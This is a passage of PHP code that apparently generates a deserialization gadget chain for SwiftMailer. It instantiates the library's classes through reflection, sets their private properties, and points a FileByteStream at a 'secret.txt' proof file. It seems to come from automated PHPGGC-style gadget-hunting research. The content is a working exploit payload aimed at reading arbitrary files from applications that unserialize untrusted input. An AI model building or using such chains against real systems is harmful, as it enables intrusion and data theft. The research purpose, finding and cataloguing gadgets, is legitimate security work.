$v268->__props = ["\x00Swift_Mime_SimpleHeaderFactory\x00encoder", "\x00Swift_Mime_SimpleHeaderFactory\x00paramEncoder", "\x00Swift_Mime_SimpleHeaderFactory\x00emailValidator", "\x00Swift_Mime_SimpleHeaderFactory\x00charset", "\x00Swift_Mime_SimpleHeaderFactory\x00addressEncoder"];
$v269 = (new \ReflectionClass('Swift_Mime_HeaderEncoder_QpHeaderEncoder'))->newInstanceWithoutConstructor();
$v269->__props = ["\x00*\x00charStream", "\x00*\x00filter"];
$v270 = (new \ReflectionClass('Swift_CharacterStream_NgCharacterStream'))->newInstanceWithoutConstructor();
$v270->__props = ["\x00Swift_CharacterStream_NgCharacterStream\x00charReader", "\x00Swift_CharacterStream_NgCharacterStream\x00charReaderFactory", "\x00Swift_CharacterStream_NgCharacterStream\x00charset", "\x00Swift_CharacterStream_NgCharacterStream\x00datas", "\x00Swift_CharacterStream_NgCharacterStream\x00datasSize", "\x00Swift_CharacterStream_NgCharacterStream\x00map", "\x00Swift_CharacterStream_NgCharacterStream\x00mapType", "\x00Swift_CharacterStream_NgCharacterStream\x00charCount", "\x00Swift_CharacterStream_NgCharacterStream\x00currentPos"];
setp($v270, "charReader", null);
setp($v270, "charReaderFactory", $v14);
setp($v270, "charset", "utf-8");
setp($v270, "datas", "");
setp($v270, "datasSize", 0);
setp($v270, "map", null);
setp($v270, "mapType", 0);
setp($v270, "charCount", 0);
setp($v270, "currentPos", 0);
setp($v269, "charStream", $v270);
setp($v269, "filter", null);
setp($v268, "encoder", $v269);
$v281 = (new \ReflectionClass('Swift_Encoder_Rfc2231Encoder'))->newInstanceWithoutConstructor();
$v281->__props = ["\x00Swift_Encoder_Rfc2231Encoder\x00charStream"];
$v282 = (new \ReflectionClass('Swift_CharacterStream_NgCharacterStream'))->newInstanceWithoutConstructor();
$v282->__props = ["\x00Swift_CharacterStream_NgCharacterStream\x00charReader", "\x00Swift_CharacterStream_NgCharacterStream\x00charReaderFactory", "\x00Swift_CharacterStream_NgCharacterStream\x00charset", "\x00Swift_CharacterStream_NgCharacterStream\x00datas", "\x00Swift_CharacterStream_NgCharacterStream\x00datasSize", "\x00Swift_CharacterStream_NgCharacterStream\x00map", "\x00Swift_CharacterStream_NgCharacterStream\x00mapType", "\x00Swift_CharacterStream_NgCharacterStream\x00charCount", "\x00Swift_CharacterStream_NgCharacterStream\x00currentPos"];
setp($v282, "charReader", null);
setp($v282, "charReaderFactory", $v14);
setp($v282, "charset", "utf-8");
setp($v282, "datas", "");
setp($v282, "datasSize", 0);
setp($v282, "map", null);
setp($v282, "mapType", 0);
setp($v282, "charCount", 0);
setp($v282, "currentPos", 0);
setp($v281, "charStream", $v282);
setp($v268, "paramEncoder", $v281);
setp($v268, "emailValidator", $v34);
setp($v268, "charset", "utf-8");
$v294 = (new \ReflectionClass('Swift_AddressEncoder_IdnAddressEncoder'))->newInstanceWithoutConstructor();
$v294->__props = [];
setp($v268, "addressEncoder", $v294);
setp($v267, "factory", $v268);
setp($v267, "headers", []);
setp($v267, "order", []);
setp($v267, "required", []);
setp($v267, "charset", "utf-8");
setp($v259, "headers", $v267);
$v299 = (new \ReflectionClass('Swift_ByteStream_FileByteStream'))->newInstanceWithoutConstructor();
$v299->__props = ["\x00Swift_ByteStream_FileByteStream\x00offset", "\x00Swift_ByteStream_FileByteStream\x00path", "\x00Swift_ByteStream_FileByteStream\x00mode", "\x00Swift_ByteStream_FileByteStream\x00reader", "\x00Swift_ByteStream_FileByteStream\x00writer", "\x00Swift_ByteStream_FileByteStream\x00seekable", "\x00*\x00sequence", "\x00Swift_ByteStream_AbstractFilterableInputStream\x00filters", "\x00Swift_ByteStream_AbstractFilterableInputStream\x00writeBuffer", "\x00Swift_ByteStream_AbstractFilterableInputStream\x00mirrors"];
setp($v299, "offset", 0);
setp($v299, "path", "/data/phpggc-hunt/projects/swiftmailer/exh/proof/fr-fr2-secret.txt");
setp($v299, "mode", "rb");
setp($v299, "reader", null);
setp($v299, "writer", null);
setp($v299, "seekable", null);
setp($v299, "sequence", 0);
setp($v299, "filters", []);
setp($v299, "writeBuffer", "");
setp($v299, "mirrors", []);
setp($v259, "body", $v299);
$v310 = (new \ReflectionClass('Swift_Mime_ContentEncoder_PlainContentEncoder'))->newInstanceWithoutConstructor();
$v310->__props = ["\x00Swift_Mime_ContentEncoder_PlainContentEncoder\x00name", "\x00Swift_Mime_ContentEncoder_PlainContentEncoder\x00canonical"];
setp($v310, "name", "7bit");
setp($v310, "canonical", true);
setp($v259, "encoder", $v310);
setp($v259, "idGenerator", $v181);
setp($v259, "boundary", null);
setp($v259, "compositeRanges", ["multipart/mixed" => [0 => 16, 1 => 256], "multipart/alternative" => [0 => 256, 1 => 4096], "multipart/related" => [0 => 4096, 1 => 65536]]);
setp($v259, "compoundLevelFilters", [69632 => [4096 => ["text/plain" => 4096, "text/html" => 65536]]]);
$v330 = (new \ReflectionClass('Swift_KeyCache_ArrayKeyCache'))->newInstanceWithoutConstructor();
$v330->__props = ["\x00Swift_KeyCache_ArrayKeyCache\x00contents", "\x00Swift_KeyCache_ArrayKeyCache\x00stream"];
setp($v330, "contents", []);
$v332 = (new \ReflectionClass('Swift_KeyCache_SimpleKeyCacheInputStream'))->newInstanceWithoutConstructor();
$v332->__props = ["\x00Swift_KeyCache_SimpleKeyCacheInputStream\x00keyCache", "\x00Swift_KeyCache_SimpleKeyCacheInputStream\x00nsKey", "\x00Swift_KeyCache_SimpleKeyCacheInputStream\x00itemKey", "\x00Swift_KeyCache_SimpleKeyCacheInputStream\x00writeThrough"];
setp($v332, "keyCache", null);
setp($v332, "nsKey", null);
setp($v332, "itemKey", null);
setp($v332, "writeThrough", null);
setp($v330, "stream", $v332);
setp($v259, "cache", $v330);
setp($v259, "immediateChildren", []);
setp($v259, "children", []);
setp($v259, "maxLineLength", 78);
setp($v259, "alternativePartOrder", ["text/plain" => 1, "text/html" => 2, "multipart/related" => 3]);
setp($v259, "id", "fc167bbd450903563f60418eddc4c71c@swift.generated");
setp($v259, "cacheKey", "s");
setp($v259, "userContentType", "text/plain");
setp($v259, "nestingLevel_2", 4096);
setp($v257, "path", $v259);
setp($v257, "mode", "rb");
setp($v257, "reader", null);
setp($v257, "writer", null);
setp($v257, "seekable", null);
setp($v257, "sequence", 0);
setp($v257, "filters", []);
setp($v257, "writeBuffer", "");
setp($v257, "mirrors", []);
setp($v217, "body", $v257);
$v356 = (new \ReflectionClass('Swift_Mime_ContentEncoder_PlainContentEncoder'))->newInstanceWithoutConstructor();
$v356->__props = ["\x00Swift_Mime_ContentEncoder_PlainContentEncoder\x00name", "\x00Swift_Mime_ContentEncoder_PlainContentEncoder\x00canonical"];
setp($v356, "name", "7bit");
setp($v356, "canonical", true);
setp($v217, "encoder", $v356);
setp($v217, "idGenerator", $v181);
setp($v217, "boundary", null);
setp($v217, "compositeRanges", ["multipart/mixed" => [0 => 16, 1 => 256], "multipart/alternative" => [0 => 256, 1 => 4096], "multipart/related" => [0 => 4096, 1 => 65536]]);
setp($v217, "compoundLevelFilters", [69632 => [4096 => ["text/plain" => 4096, "text/html" => 65536]]]);
$v376 = (new \ReflectionClass('Swift_KeyCache_NullKeyCache'))->newInstanceWithoutConstructor();
$v376->__props = [];
setp($v217, "cache", $v376);
setp($v217, "immediateChildren", []);
setp($v217, "children", []);
setp($v217, "maxLineLength", 78);
setp($v217, "alternativePartOrder", ["text/plain" => 1, "text/html" => 2, "multipart/related" => 3]);
setp($v217, "id", "faf8b6893d9c0d5df30dffcc68508a57@swift.generated");
setp($v217, "cacheKey", "k");
setp($v217, "userContentType", "text/plain");
setp($v217, "nestingLevel_2", 4096);
setp($v1, "cacheKey", $v217);
setp($v1, "userContentType", "text/plain");
setp($v1, "nestingLevel_2", 4096);

echo hunt_ws($v1);
}
